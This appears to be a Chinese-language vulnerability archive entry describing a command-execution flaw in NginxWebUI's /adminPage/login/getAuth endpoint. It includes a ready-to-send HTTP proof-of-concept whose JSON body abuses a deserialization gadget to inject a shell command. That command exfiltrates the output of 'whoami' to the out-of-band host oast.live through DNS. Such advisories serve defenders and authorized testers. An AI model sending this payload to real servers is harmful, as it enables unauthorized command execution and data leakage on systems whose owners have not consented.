---
title: NginxWebUI /adminPage/login/getAuth 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: ''
product: NginxWebUI
published: '2026-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/-mY_UcA3UOBhiGvXl5YYL8XjMcSkS1H_n2HyaBdqhiPlvy52NSjPdj2sEwkCKW9sFSO39A_qPJiRgBGP5weo-GNWxQEK0KKvn3Gy26ss
references:
- https://gobysec.net/updates#
---

# NginxWebUI /adminPage/login/getAuth 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-mY_UcA3UOBhiGvXl5YYL8XjMcSkS1H_n2HyaBdqhiPlvy52NSjPdj2sEwkCKW9sFSO39A_qPJiRgBGP5weo-GNWxQEK0KKvn3Gy26ss) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：NginxWebUI
- **收录日期**：2026-07-24
- **PoC 状态**：Public

## 描述

NginxWebUI 是一款面向 Nginx 服务管理的 Web 可视化运维工具，提供站点配置、证书管理、反向代理、负载均衡、远程管理和在线发布等功能，常用于服务器 Nginx 配置集中化管理场景。NginxWebUI /adminPage/login/getAuth 接口存在命令执行漏洞，攻击者可通过该接口执行系统命令，获取服务器权限或进一步控制业务系统。

## PoC

```http
POST /adminPage/login/getAuth HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Knoppix; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0
Connection: close
Content-Length: 261
Content-Type: application/json
Accept-Encoding: gzip

{
"name": {
    "@type": "sun.print.UnixPrintServiceLookup", 
    "lpcFirstCom": [
        ";ping -nc 2 `whoami`.oast.live;"
        ]
    }
}
```

独立文件：[`pocs/2026/2026_nginxwebui-adminpage-login-getauth-命令执行漏洞.http`](../../pocs/2026/2026_nginxwebui-adminpage-login-getauth-命令执行漏洞.http)


## 参考链接

- https://gobysec.net/updates#
